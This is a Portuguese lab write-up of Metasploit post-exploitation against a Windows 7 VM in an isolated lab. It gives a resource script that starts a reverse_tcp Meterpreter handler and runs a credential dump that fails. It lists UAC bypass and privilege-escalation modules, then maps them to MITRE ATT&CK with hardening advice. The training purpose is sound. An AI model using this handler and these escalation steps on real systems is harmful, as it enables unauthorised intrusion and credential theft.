# Lab 11: Automação de Pós-Exploração (Resource Scripts), Reconhecimento Interno e Auditoria de Vulnerabilidades Locais

**Autor:** Anderson Yamashita Correa  
**Data:** 18 de Dezembro de 2026  
**Categoria:** Pós-Exploração, Reconhecimento Interno e Blue Team / Hardening  
**Ambiente:** VirtualBox (Rede Host-Only `192.168.56.0/24`)  

---

## 1. Objetivo

Documentar a execução técnica de pós-exploração automatizada em ambiente Windows utilizando **Resource Scripts (`.rc`)** no Metasploit Framework, seguida de enumeração avançada de host e rede interna, identificação de vetores locais de escalonamento de privilégios (`local_exploit_suggester`), análise de incompatibilidade de arquitetura (`x86` vs. `x64`) e proposição de controles defensivos (*Hardening* e detecção SOC) mapeados ao **MITRE ATT&CK**.

---

## 2. Topologia e Ferramentas Utilizadas

* **Estação de Análise (Atacante):** Kali Linux (`192.168.56.102`)
* **Alvo de Validação:** Windows 7 Professional SP1 x64 (`Anderson-PC` — `192.168.56.104`, Build `7600`)
* **Hosts Ativos Descobertos na Sub-rede:** `192.168.56.1` (Gateway Host-Only), `192.168.56.100` (DHCP), `192.168.56.101` (Metasploitable 2), `192.168.56.102` (Kali Linux) e `192.168.56.104` (Windows 7)
* **Ferramentas e Módulos:**
  * Metasploit Framework (`msfconsole -r meterpreter.rc`, `exploit/multi/handler`)
  * `post/windows/manage/migrate`
  * `post/windows/gather/checkvm`
  * `post/windows/gather/enum_shares`
  * `post/windows/gather/enum_applications`
  * `post/windows/gather/dumplinks`
  * `post/windows/gather/arp_scanner`
  * `post/windows/gather/credentials/credential_collector`
  * `post/multi/recon/local_exploit_suggester`

---

## 3. Execução Técnica e Evidências

### 3.1 Automação de Listener com Resource Script (`meterpreter.rc`)
Para agilizar a inicialização do *handler* reverso e padronizar a resposta a conexões recebidas, foi criado o script de automação `meterpreter.rc`:

```text
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set lhost 192.168.56.102
set lport 4444
exploit -z
```

A execução via `msfconsole -r meterpreter.rc` inicializou automaticamente o servidor TCP reverso em segundo plano (`exploit -z`) na porta `4444` e estabeleceu a **Sessão 1** com o host `Anderson-PC` (`192.168.56.104`).

![Automação com meterpreter.rc e sysinfo](external/image_lb071w.png)

O comando `sysinfo` confirmou que o sistema operacional alvo possui arquitetura nativa **x64** (`Windows 7 6.1 Build 7600`), enquanto o payload inicial da Sessão 1 operava sob emulação **x86/windows** (`SysWOW64`).

---

### 3.2 Estabilização de Processo e Enumeração de Host (`Discovery`)
Após migrar a sessão para o processo `notepad.exe` (PID `2948` via `post/windows/manage/migrate`), foram executados módulos de coleta de informações locais:

1. **Detecção de Virtualização (`checkvm`):** Confirmou que o alvo opera em ambiente virtualizado **Oracle VM VirtualBox**.
2. **Inventário de Softwares (`enum_applications`):** Extraiu a lista de aplicações instaladas (incluindo *Oracle VM VirtualBox Guest Additions*, *TightVNC* e *Microsoft Visual C++ Redistributable*), salvando o relatório em `/root/.msf4/loot/`.
3. **Extração de Atalhos Recentes (`dumplinks`):** Analisou o diretório `C:\Users\Anderson\AppData\Roaming\Microsoft\Windows\Recent\`, identificando o arquivo `teste.lnk`.
4. **Mapeamento de Rede Interna (`arp_scanner`):** A varredura ARP na faixa `192.168.56.1/24` identificou todos os dispositivos ativos no segmento local sem depender de pacotes ICMP.

![Execução de dumplinks, credential_collector e arp_scanner](external/image__IUoo_.png)

#### Análise de Falha por Incompatibilidade de Arquitetura (`x86` vs. `x64`)
Ao tentar executar `post/windows/gather/credentials/credential_collector` diretamente na Sessão 1, o módulo retornou o erro:
> `Post aborted due to failure: unknown: Error accessing hashes, did you migrate to a process that matched the target's architecture?`

**Diagnóstico Técnico:** Como o processo `lsass.exe` (PID `448`) e o banco de registro **SAM** residem no espaço de memória nativo **x64** do Windows 7, uma sessão Meterpreter rodando em **x86** (`SysWOW64`) não consegue ler diretamente as estruturas de memória do processo de autenticação nem extrair hashes sem antes migrar ou escalar para um processo nativo **x64** com privilégios `NT AUTHORITY\SYSTEM`.

---

### 3.3 Auditoria de Vulnerabilidades Locais (`local_exploit_suggester`)
Para identificar vetores viáveis de elevação de privilégios e transição de arquitetura (`x86` → `x64`), foi executado o módulo `post/multi/recon/local_exploit_suggester` com `SHOWDESCRIPTION true`.

![Resultados do local_exploit_suggester](external/image_PkUYur.png)

Principais vetores identificados na superfície do Windows 7 Build `7600`:

| Módulo Metasploit | Vetor / CVE | Impacto Técnico |
| :--- | :--- | :--- |
| `exploit/windows/local/bypassuac_comhijack` | Hijacking de chave COM em `HKCU` | Contorno de UAC com suporte a entrega de payload nativo **x64** a partir de sessão **x86** |
| `exploit/windows/local/bypassuac_eventvwr` | Sequestro de registro via `eventvwr.exe` | Execução elevada sem alerta visual de UAC |
| `exploit/windows/local/cve_2020_0787_bits_arbitrary_file_move` | **CVE-2020-0787** (Serviço BITS) | Escalonamento para `NT AUTHORITY\SYSTEM` via DLL Hijacking |
| `exploit/windows/local/ms10_092_schelevator` | **MS10-092** (Task Scheduler 2.0) | Manipulação de checksum CRC32 em tarefas agendadas para execução como `SYSTEM` |
| `exploit/windows/local/ms16_075_reflection_juicy` | **MS16-075** (DCOM/RPC Reflection) | Impersonação de token `SYSTEM` via reflexão Net-NTLM |
| `exploit/windows/persistence/accessibility_features_debugger` | *Image File Execution Options* (`sethc.exe`) | Persistência e acesso `SYSTEM` na tela de logon (Sticky Keys) |

![Vetores adicionais de kernel e persistência](external/image_KC2I6R.png)

---

## 4. Mapeamento MITRE ATT&CK

| Tática | Técnica | ID MITRE | Evidência no Laboratório |
| :--- | :--- | :--- | :--- |
| **Execution** | Command and Scripting Interpreter | `T1059` | Automação de listener via Resource Script (`meterpreter.rc`) |
| **Privilege Escalation** | Abuse Elevation Control Mechanism: Bypass UAC | `T1548.002` | Identificação de `bypassuac_comhijack` e `bypassuac_eventvwr` |
| **Privilege Escalation** | Exploitation for Privilege Escalation | `T1068` | Detecção de falhas locais (`CVE-2020-0787`, `MS10-092`, `MS16-075`) |
| **Persistence** | Event Triggered Execution: Accessibility Features | `T1546.008` | Vetor `accessibility_features_debugger` (`sethc.exe` / `utilman.exe`) |
| **Discovery** | Virtualization/Sandbox Evasion: System Checks | `T1497.001` | Módulo `checkvm` identificando ambiente VirtualBox |
| **Discovery** | Software Discovery | `T1518` | Módulo `enum_applications` inventariando pacotes instalados |
| **Discovery** | System Network Configuration Discovery | `T1016` | Módulo `arp_scanner` mapeando hosts ativos na rede `192.168.56.1/24` |
| **Credential Access** | OS Credential Dumping: Security Account Manager | `T1003.002` | Tentativa de extração com `credential_collector` bloqueada por arquitetura |

---

## 5. Plano de Remediação e Hardening (Blue Team / SOC)

1. **Gestão de Patches e Atualizações Críticas:**
   * Aplicar atualizações cumulativas de segurança para mitigar falhas críticas de escalonamento local (**CVE-2020-0787**, **MS16-075**, **MS10-092** e vulnerabilidades de kernel em `win32k.sys`) e migrar sistemas legados (Windows 7) para versões suportadas com *Credential Guard* ativo.
2. **Endurecimento de UAC e Controle de Privilégios:**
   * Configurar o Controle de Conta de Usuário (UAC) no nível máximo (*Always Notify*) via GPO e remover contas de uso diário do grupo `Administradores` locais, aplicando o princípio do menor privilégio (*Least Privilege*).
3. **Monitoramento de Registro e Persistência (EDR / Sysmon):**
   * Criar regras de alerta no SIEM para alterações suspeitas em chaves COM sob `HKCU\Software\Classes\CLSID` (indicador de *COM Hijacking*) e modificações na chave `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options` (Event ID `13` no Sysmon).
4. **Detecção de Varreduras Internas e Processos Suspeitos:**
   * Monitorar picos anômalos de requisições ARP originadas de estações de trabalho (*ARP Sweep*) e auditar criação de processos filhos anômalos a partir de `notepad.exe` ou executáveis em `AppData\Local\Temp` (Event ID `4688` / Sysmon Event ID `1`).
